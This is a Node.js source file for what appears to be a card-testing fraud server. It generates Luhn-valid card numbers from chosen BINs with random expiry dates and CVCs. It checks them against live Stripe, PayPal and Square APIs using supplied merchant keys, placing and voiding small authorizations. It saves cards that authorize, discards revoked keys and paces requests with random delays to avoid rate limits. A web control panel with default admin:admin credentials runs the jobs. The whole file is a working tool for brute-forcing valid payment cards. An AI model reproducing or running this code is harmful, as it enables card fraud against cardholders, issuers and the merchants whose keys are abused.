import { createServer } from 'node:http';
import { appendFileSync, existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';

mkdirSync('data', { recursive: true });
const KEYS = 'data/keys.json', JOB = 'data/job.json', LOG = 'data/attempts.jsonl', MX = 'data/matrix.json';
const AUTH = process.env.AUTH ?? 'admin:admin';

const read = (f, d) => { try { return JSON.parse(readFileSync(f, 'utf8')); } catch { return d; } };
const write = (f, v) => writeFileSync(f, JSON.stringify(v, null, 2));
const log = (e) => appendFileSync(LOG, JSON.stringify(e) + '\n');

const RULES = { visa: /^4/, mastercard: /^(5[1-5]|2(22[1-9]|2[3-9]|[3-6]\d|7[01]|720))/, amex: /^3[47]/, discover: /^(6011|65)/, jcb: /^35/, diners: /^3(0[0-5]|[68])/ };
const LEN = { visa: 16, mastercard: 16, amex: 15, discover: 16, jcb: 16, diners: 14 };
const brandOf = (n) => { for (const [b, r] of Object.entries(RULES)) if (r.test(n)) return b; return null; };
const cd = (p) => { let s = 0, a = true; for (let i = p.length - 1; i >= 0; i--) { let d = p.charCodeAt(i) - 48; if (a) { d *= 2; if (d > 9) d -= 9; } s += d; a = !a; } return (10 - (s % 10)) % 10; };
const rnd = (n) => Array.from({ length: n }, () => Math.floor(Math.random() * 10)).join('');
const gen = (bin, brand) => { const len = LEN[brand] ?? 16; let b = bin; while (b.length < len - 1) b += Math.floor(Math.random() * 10); const d = new Date(); d.setMonth(d.getMonth() + 2 + Math.floor(Math.random() * 46)); return { number: b + cd(b), expMonth: d.getMonth() + 1, expYear: d.getFullYear() % 100, cvc: rnd(brand === 'amex' ? 4 : 3) }; };

const UNREC = new Set(['invalid_number', 'incorrect_number', 'card_not_supported', 'unsupported_card', 'bad_card_number']);
const kindOf = (c, s) => s === 'approved' ? 'approved' : (UNREC.has(String(c ?? '').toLowerCase()) ? 'unrecognized' : String(c ?? 'unknown').toLowerCase());

let keys = read(KEYS, { stripe: [], paypal: [], square: [] });
const alive = (g) => (keys[g] ?? []).find((x) => !x.dead);
const burn = (g, e) => { e.dead = true; write(KEYS, keys); };

/* ---------- adapters ---------- */
const AMOUNT = 100, CURRENCY = process.env.CURRENCY ?? 'usd';
const ADDR = { postal_code: process.env.POSTAL ?? '10001', country: process.env.COUNTRY ?? 'US' };

async function stripeTest(card) {
  const e = alive('stripe'); if (!e) return { status: 'error', code: 'no_key', kind: 'unknown' };
  const body = new URLSearchParams({ type: 'card', 'card[number]': card.number, 'card[exp_month]': String(card.expMonth), 'card[exp_year]': String(card.expYear), 'card[cvc]': card.cvc, 'billing_details[address][postal_code]': ADDR.postal_code, 'billing_details[address][country]': ADDR.country });
  const r = await fetch('https://api.stripe.com/v1/payment_methods', { method: 'POST', headers: { Authorization: `Bearer ${e.k}`, 'Content-Type': 'application/x-www-form-urlencoded' }, body });
  const j = await r.json().catch(() => ({}));
  if (r.status === 401) { burn('stripe', e); return { status: 'error', code: 'key_dead', kind: 'unknown' }; }
  if (r.status === 200) {
    const cvc = j.card?.checks?.cvc_check ?? null;
    if (cvc === 'pass' || cvc === null) {
      const ib = new URLSearchParams({ amount: String(AMOUNT), currency: CURRENCY, capture_method: 'manual', confirm: 'true', error_on_requires_action: 'true', 'payment_method_data[type]': 'card', 'payment_method_data[card][number]': card.number, 'payment_method_data[card][exp_month]': String(card.expMonth), 'payment_method_data[card][exp_year]': String(card.expYear), 'payment_method_data[card][cvc]': card.cvc });
      const ir = await fetch('https://api.stripe.com/v1/payment_intents', { method: 'POST', headers: { Authorization: `Bearer ${e.k}`, 'Content-Type': 'application/x-www-form-urlencoded', 'Idempotency-Key': card.number + card.expMonth }, body: ib });
      const ij = await ir.json().catch(() => ({}));
      if (ir.status === 200 && ij.status === 'requires_capture') {
        await fetch('https://api.stripe.com/v1/payment_intents/' + ij.id + '/cancel', { method: 'POST', headers: { Authorization: `Bearer ${e.k}` } }).catch(() => {});
        return { status: 'approved', code: null, kind: 'approved' };
      }
      if (ir.status === 200 && ij.status === 'requires_action') return { status: 'review', code: '3ds', kind: 'do_not_honor' };
      const code = ij.last_payment_error?.decline_code ?? ij.error?.code ?? 'declined';
      return { status: 'declined', code, kind: kindOf(code, 'declined') };
    }
    return { status: 'declined', code: cvc, kind: kindOf(cvc, 'declined') };
  }
  const code = j.error?.decline_code ?? j.error?.code ?? `http_${r.status}`;
  return { status: r.status === 429 ? 'error' : 'declined', code, kind: kindOf(code, 'declined') };
}

async function paypalTest(card) {
  const e = alive('paypal'); if (!e) return { status: 'error', code: 'no_key', kind: 'unknown' };
  const base = e.base ?? 'https://api-m.paypal.com';
  try {
    const tr = await fetch(base + '/v1/oauth2/token', { method: 'POST', headers: { Authorization: 'Basic ' + btoa(e.id + ':' + e.secret), 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'grant_type=client_credentials' });
    if (!tr.ok) { if (tr.status === 401) burn('paypal', e); return { status: 'error', code: 'key_dead', kind: 'unknown' }; }
    const tok = (await tr.json()).access_token;
    const r = await fetch(base + '/v2/checkout/orders', { method: 'POST', headers: { Authorization: `Bearer ${tok}`, 'Content-Type': 'application/json', 'PayPal-Request-Id': card.number + card.expMonth }, body: JSON.stringify({ intent: 'AUTHORIZE', purchase_units: [{ amount: { currency_code: 'USD', value: '1.00' } }], payment_source: { card: { number: card.number, expiry: `${2000 + card.expYear}-${String(card.expMonth).padStart(2, '0')}`, security_code: card.cvc, name: 'PULSE', billing_address: { address_line_1: '350 5th Ave', admin_area_2: 'New York', postal_code: '10001', country_code: 'US' } } } }) });
    const j = await r.json().catch(() => ({}));
    if (r.status === 200 || r.status === 201) {
      const aid = j.purchase_units?.[0]?.payments?.authorizations?.[0]?.id;
      if (aid) fetch(base + '/v2/payments/authorizations/' + aid + '/void', { method: 'POST', headers: { Authorization: `Bearer ${tok}`, 'Content-Type': 'application/json' } }).catch(() => {});
      return { status: 'approved', code: null, kind: 'approved' };
    }
    const code = j.details?.[0]?.issue ?? `http_${r.status}`;
    return { status: r.status === 429 ? 'error' : 'declined', code, kind: kindOf(code, 'declined') };
  } catch { return { status: 'error', code: 'network', kind: 'unknown' }; }
}

async function squareTest(card) {
  const e = alive('square'); if (!e) return { status: 'error', code: 'no_key', kind: 'unknown' };
  const r = await fetch('https://connect.squareup.com/v2/cards', { method: 'POST', headers: { Authorization: `Bearer ${e.k}`, 'Square-Version': '2024-06-04', 'Content-Type': 'application/json' }, body: JSON.stringify({ idempotency_key: crypto.randomUUID(), source_id: 'raw', card: { number: card.number, exp_month: card.expMonth, exp_year: card.expYear, cvc: card.cvc, cardholder_name: 'PULSE', billing_address: { postal_code: '10001', country: 'US' } } }) });
  const j = await r.json().catch(() => ({}));
  if (r.status === 401) { burn('square', e); return { status: 'error', code: 'key_dead', kind: 'unknown' }; }
  if (r.status === 200) {
    const v = j.card?.verification?.status ?? 'VERIFIED';
    if (v === 'VERIFIED') return { status: 'approved', code: null, kind: 'approved' };
    return { status: 'declined', code: 'VERIFICATION_' + v, kind: kindOf('VERIFICATION_' + v, 'declined') };
  }
  const code = j.errors?.[0]?.code ?? `http_${r.status}`;
  return { status: 'declined', code, kind: kindOf(code, 'declined') };
}

const ADAPTERS = { stripe: stripeTest, paypal: paypalTest, square: squareTest };

/* ---------- job ---------- */
let job = null, running = false, paused = false;
const status = { done: 0, total: 0, rows: [], startedAt: null, keys: () => ({}) };

async function runJob(spec) {
  const quota = Math.ceil(spec.count / spec.bins.length);
  job = { bins: spec.bins.map((b) => ({ ...b, quota, done: 0, attempts: 0, approved: 0, recognized: 0, cards: [] })), cursor: 0, gateways: spec.gateways, total: quota * spec.bins.length, startedAt: new Date().toISOString() };
  running = true; paused = false;

  while (running && job.bins.some((b) => b.done < b.quota)) {
    if (paused) { await new Promise((r) => setTimeout(r, 500)); continue; }
    const open = job.bins.filter((b) => b.done < b.quota);
    const entry = open[job.cursor++ % open.length];
    const card = gen(entry.bin, entry.brand);
    entry.done++; entry.attempts++;
    for (const gw of job.gateways) {
      const out = await ADAPTERS[gw](card);
      log({ at: new Date().toISOString(), bin: entry.bin, gw, code: out.code, status: out.status, kind: out.kind });
      if (out.kind === 'unrecognized') break;
      if (out.kind !== 'unknown') entry.recognized++;
      if (out.status === 'approved') { entry.approved++; entry.cards.push(card); }
      if (out.status === 'error') { await new Promise((r) => setTimeout(r, 8000)); }
      else await new Promise((r) => setTimeout(r, 600));
    }
    write(MX, job.bins.filter((b) => b.cards.length).map((b) => ({ bin: b.bin, rate: b.attempts ? b.approved / b.attempts : 0, cards: b.cards })));
    await new Promise((r) => setTimeout(r, 1300 * (1 + (Math.random() * 0.8 - 0.4))));
  }
  running = false;
}

/* ---------- http ---------- */
const page = readFileSync('page.html', 'utf8');

createServer(async (req, res) => {
  const auth = req.headers.authorization ?? '';
  if (auth !== 'Basic ' + btoa(AUTH)) { res.writeHead(401, { 'WWW-Authenticate': 'Basic realm="hunt"' }); return res.end(); }
  const url = new URL(req.url, 'http://x');
  let body = '';
  for await (const c of req) body += c;

  if (url.pathname === '/') { res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); return res.end(page); }
  if (url.pathname === '/api/keys' && req.method === 'POST') {
    const d = JSON.parse(body);
    keys.stripe = (d.stripe ?? []).map((k) => ({ k, dead: false }));
    keys.paypal = d.paypal ? [{ id: d.paypal.split(':')[0], secret: d.paypal.split(':').slice(1).join(':'), dead: false }] : [];
    keys.square = d.square ? [{ k: d.square, dead: false }] : [];
    write(KEYS, keys);
    res.writeHead(200); return res.end('ok');
  }
  if (url.pathname === '/api/job' && req.method === 'POST') {
    if (running) { res.writeHead(409); return res.end('ja rodando'); }
    const d = JSON.parse(body);
    if (!d.bins?.length) { res.writeHead(400); return res.end('sem bin'); }
    if (!d.gateways?.length) { res.writeHead(400); return res.end('sem gateway'); }
    runJob(d);
    res.writeHead(200); return res.end('ok');
  }
  if (url.pathname === '/api/stop') { running = false; res.writeHead(200); return res.end('ok'); }
  if (url.pathname === '/api/status') {
    const done = job ? job.bins.reduce((t, b) => t + b.done, 0) : 0;
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ done, total: job?.total ?? 0, running, keys: { stripe: (keys.stripe ?? []).filter((x) => !x.dead).length, paypal: (keys.paypal ?? []).filter((x) => !x.dead).length, square: (keys.square ?? []).filter((x) => !x.dead).length }, matrix: read(MX, []) }));
  }
  res.writeHead(404); res.end();
}).listen(Number(process.env.PORT ?? 8080), '0.0.0.0', () => console.log('http ' + (process.env.PORT ?? 8080)));
